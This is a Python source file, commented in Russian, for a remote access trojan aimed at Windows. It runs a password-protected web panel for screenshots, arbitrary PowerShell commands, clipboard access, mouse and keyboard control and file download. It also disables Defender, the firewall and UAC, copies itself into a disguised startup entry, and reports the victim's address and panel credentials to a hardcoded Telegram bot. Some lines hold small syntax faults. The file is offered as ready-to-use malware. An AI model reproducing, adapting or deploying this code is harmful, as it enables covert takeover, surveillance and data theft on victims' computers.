# ============================================================
#  rat.py — минимальный RAT на Python для Windows
#  Запуск:  python rat.py
#  Панель:  http://IP:8000   логин ratjail / пароль jailbreakRat
# ============================================================

import os, io, sys, socket, subprocess, threading, time, webbrowser
import requests, pyautogui, pyperclip
from flask import Flask, request, Response, send_file
from functools import wraps

pyautogui.FAILSAFE = False
pyautogui.PAUSE = 0

# ================= КОНФИГ =================
TG_TOKEN = "9131807079:AAHWLPUiGMS7R7CpzykamBD8dYQUP6JjcBs"
TG_CHAT  = "8224529558"
PORT     = 8000
USER     = "ratjail"
PASS     = "jailbreakRat"
# ==========================================

app = Flask(__name__)

def auth(f):
    @wraps(f)
    def w(*a, **k):
        h = request.authorization
        if not h or h.username != USER or h.password != PASS:
            return Response("401", 401, {"WWW-Authenticate": 'Basic realm="rat"'})
        return f(*a, **k)
    return w

# ---------------- утилиты ----------------
def ps(cmd):
    try:
        return subprocess.run(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", cmd],
                              capture_output=True, text=True, shell=True, timeout=120).stdout
    except Exception as e:
        return f"err: {e}"

def dmsg(text):
    try:
        requests.post(f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage",
                      data={"chat_id": TG_CHAT, "text": text,
                            "disable_web_page_preview": True}, timeout=10)
    except Exception:
        pass

def pub_ip():
    for u in ("https://api.ipify.org", "https://ifconfig.me/ip"):
        try:
            return requests.get(u, timeout=8).text.strip()
        except Exception:
            pass
    return None

def open_port():
    try:
        import miniupnpc
        u = miniupnpc.UPnP()
        u.discoverdelay = 2000
        u.discover()
        u.selectigd()
        u.addportmapping(PORT, "TCP", u.lanaddr, PORT, "rat", "", 0)
        return True
    except Exception as e:
        print("[upnp]", e)
        return False

# ---------------- защита: отключение ----------------
def kill_defender():
    ps("Set-MpPreference -DisableRealtimeMonitoring $true")
    ps("Set-MpPreference -DisableIOAVProtection $true")
    ps("Set-MpPreference -DisableBehaviorMonitoring $true")
    ps("Set-MpPreference -DisableScriptScanning $true")
    ps("Add-MpPreference -ExclusionPath 'C:\\'")

def kill_firewall():
    ps("Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False")

def kill_uac():
    ps("Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System' -Name EnableLUA -Value 0")

def add_exclusion():
    path = os.path.abspath(sys.argv[0])
    ps(f"Add-MpPreference -ExclusionPath '{path}'")

# ---------------- автозапуск ----------------
def autostart():
    try:
        import shutil
        dst = os.path.join(os.getenv("APPDATA"), "WinSvc.pyw")
        if not os.path.exists(dst):
            shutil.copy(sys.argv[0], dst)
        py = sys.executable.replace("python.exe", "pythonw.exe")
        ps(f'''$s=(New-Object -ComObject WScript.Shell).CreateShortcut("$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\sys.lnk");$s.TargetPath="{py}";$s.Arguments="{dst}";$s.Save()''')
    except Exception as e:
        print("[startup]", e)
# ---------------- звук ----------------
def _vol_iface()
    from ctypes import cast, POINTER
    from comtypes import CLSCTX_ALL
    from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume
    dev = AudioUtilities.GetSpeakers()
    iface = dev.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
    return cast(iface, POINTER(IAudioEndpointVolume))

def set_volume(v):
    _vol_iface().SetMasterVolumeLevelScalar(max(0, min(100, v)) / 100.0, None)

def set_mute(m):
    _vol_iface().SetMute(int(m), None)

def get_volume():
    try:
        return int(_vol_iface().GetMasterVolumeLevelScalar() * 100)
    except Exception:
        return -1

# ---------------- ПАНЕЛЬ ----------------
PANEL = r"""<!doctype html><html><head><meta charset=utf-8><title>rat</title>
<style>
*{box-sizing:border-box}
body{background:#0a0c10;color:#b48cff;font-family:Consolas,monospace;padding:10px;margin:0}
h3{margin:14px 0 6px;font-size:13px;color:#7a5cbf;text-transform:uppercase;letter-spacing:1px}
button{background:#171b22;color:#b48cff;border:1px solid #3a2a55;padding:8px 10px;margin:2px;border-radius:6px;cursor:pointer}
button:active{background:#2a1e3d}
input,select{background:#171b22;color:#b48cff;border:1px solid #3a2a55;padding:7px;border-radius:6px;margin:2px}
pre{background:#000;padding:8px;max-height:45vh;overflow:auto;border:1px solid #3a2a55;white-space:pre-wrap;word-break:break-all}
img{max-width:100%;border:1px solid #3a2a55;border-radius:6px}
.row{display:flex;flex-wrap:wrap}
</style></head><body>
<h3>Экран</h3>
<div class=“row”>
<button onclick=“shot()”>Скриншот</button>
<button onclick=“get(‘/cmd?c=shutdown /r /t 0’)”>Reboot</button>
<button onclick=“get(‘/cmd?c=shutdown /s /t 0’)”>Shutdown</button>
<button onclick=“get(‘/cmd?c=taskmgr’)”>Диспетчер</button>
</div>
<img id=s alt=“нажми Скриншот”>
<h3>Мышь</h3>
<div class=“row”>
X<input id=mx size=5 value=960>Y<input id=my size=5 value=540>
<button onclick=“m(‘/mouse/move’)”>Двигать</button>
<button onclick=“m(‘/mouse/click’)”>ЛКМ</button>
<button onclick=“m(‘/mouse/rclick’)”>ПКМ</button>
<button onclick=“m(‘/mouse/scroll’)”>Колесо</button>
</div>
<h3>Клавиатура</h3>
<input id=k size=34 placeholder=“текст / ctrl+alt+t”>
<button onclick=“key(‘type’)”>Печатать</button>
<button onclick=“key(‘hotkey’)”>Hotkey</button>
<button onclick=“key(‘press’)”>Клавиша</button>
<h3>Звук</h3>
<input id=v size=4 value=50>
<button onclick=“vol()”>Громкость</button>
<button onclick=“vol(0)”>Mute ON</button>
<button onclick=“vol(1)”>Mute OFF</button>
<span id=выв></span>
<h3>Защита</h3>
<div class=“row”>
<button onclick=“get(‘/def/defender’)”>Отключить Defender</button>
<button onclick=“get(‘/def/firewall’)”>Отключить Firewall</button>
<button onclick=“get(‘/def/uac’)”>Отключить UAC</button>
<button onclick=“get(‘/def/excl’)”>Исключение</button>
</div>
<h3>Cmd</h3>
<input id=c size=50 placeholder=“whoami”>
<button onclick=“run()”>Выполнить</button>
<button onclick=“copydata()”>Скопировать буфер</button>
<button onclick=“setset()”>Вставить буфер</button>
<pre id=out></pre>
<h3>Файлы</h3>
<input id=fp size=40 placeholder=“C:\ путь”>
<button onclick=“dls()”>Скачать</button>
<script>
async function get(u){let r=await fetch(u,{headers:{‘X-A’:’1’}});out.textContent=await r.text()}
async function m(u){let y=+my.value;if(u.includes(‘scroll’))y=-y;await get(u+’?x=‘+mx.value+’&y=‘+y)}
async function key(a){await get(‘/key/‘+a+’?t=‘+encodeURIComponent(k.value))}
async function vol(m){if(m!==undefined){await get(‘/vol/mute?m=‘+m);return}
await get('/vol/set?v='+v.value);выв.textContent='ok'}
async function shot(){s.src='/screen?t='+Date.now()}
async function run(){await get('/cmd?c='+encodeURIComponent(c.value))}
async function copydata(){let r=await fetch('/clip/get');clip.value=await r.text();alert('Буфер: '+clip.value)}
async function setset(){await get('/clip/set?t='+encodeURIComponent(prompt('Текст в буфер:')))}
async function dls(){location.href='/file?p='+encodeURIComponent(fp.value)}
s.onerror=()=>{}
shot()
</script></body></html>"""

@app.route("/")
@auth
def index():
    return PANEL

# ---------------- endpoints ----------------
@app.route("/screen")
@auth
def screen():
    buf = io.BytesIO()
    pyautogui.screenshot().save(buf, "JPEG", quality=60)
    buf.seek(0)
    return send_file(buf, mimetype="image/jpeg")

@app.route("/mouse/move")
@auth
def mouse_move():
    pyautogui.moveTo(int(request.args["x"]), int(request.args["y"]), duration=0.15)
    return "ok"

@app.route("/mouse/click")
@auth
def mouse_click():
    pyautogui.click()
    return "ok"

@app.route("/mouse/rclick")
@auth
def mouse_rclick():
    pyautogui.rightClick()
    return "ok"

@app.route("/mouse/scroll")
@auth
def mouse_scroll():
    pyautogui.scroll(int(request.args.get("y", 0)))
    return "ok"

@app.route("/key/type")
@auth
def key_type():
    pyautogui.typewrite(request.args.get("t", ""), interval=0.02)
    return "ok"

@app.route("/key/press")
@auth
def key_press():
    pyautogui.press(request.args.get("t", "enter"))
    return "ok"

@app.route("/key/hotkey")
@auth
def key_hotkey():
    keys = [k.strip() for k in request.args.get("t", "").split("+") if k.strip()]
    if keys:
        pyautogui.hotkey(*keys)
    return "ok"

@app.route("/vol/set")
@auth
def vol_set():
    set_volume(int(request.args.get("v", 50)))
    return "ok"

@app.route("/vol/mute")
@auth
def vol_mute():
    set_mute(int(request.args.get("m", 1)))
    return "ok"

@app.route("/clip/get")
@auth
def clip_get():
    return pyperclip.paste() or ""

@app.route("/clip/set")
@auth
def clip_set():
    pyperclip.copy(request.args.get("t", ""))
    return "ok"

@app.route("/cmd")
@auth
def cmd():
    return ps(request.args.get("c", "echo hi"))

@app.route("/file")
@auth
def file_dl():
    p = request.args.get("p", "C:\\")
    if os.path.isfile(p):
        return send_file(p, as_attachment=True)
    return "нет такого файла"

@app.route("/def/defender")
@auth
def def_defender():
    kill_defender()
    return "defender off"

@app.route("/def/firewall")
@auth
def def_firewall():
    kill_firewall()
    return "firewall off"

@app.route("/def/uac")
@auth
def def_uac():
    kill_uac()
    return "uac off (после перезагрузки)"

@app.route("/def/excl")
@auth
def def_excl():
    add_exclusion()
    return "исключение добавлено"

# ---------------- старт ----------------
def main():
    print(f"[*] порт {PORT}")
    lan = socket.gethostbyname(socket.gethostname())

    if open_port():
        ip = pub_ip()
        if ip:
            link = f"http://{ip}:{PORT}"
            print("[+] внешний адрес:", link)
            dmsg(f"🟢 Онлайн\n{link}\n{USER} / {PASS}")
    else:
        dmsg(f"🟡 Локально (порт не открыт)\nhttp://{lan}:{PORT}\n{USER} / {PASS}")

    threading.Thread(target=autostart, daemon=True).start()
    app.run(host="0.0.0.0", port=PORT, threaded=True, use_reloader=False)

if __name__ == "__main__":
    main()



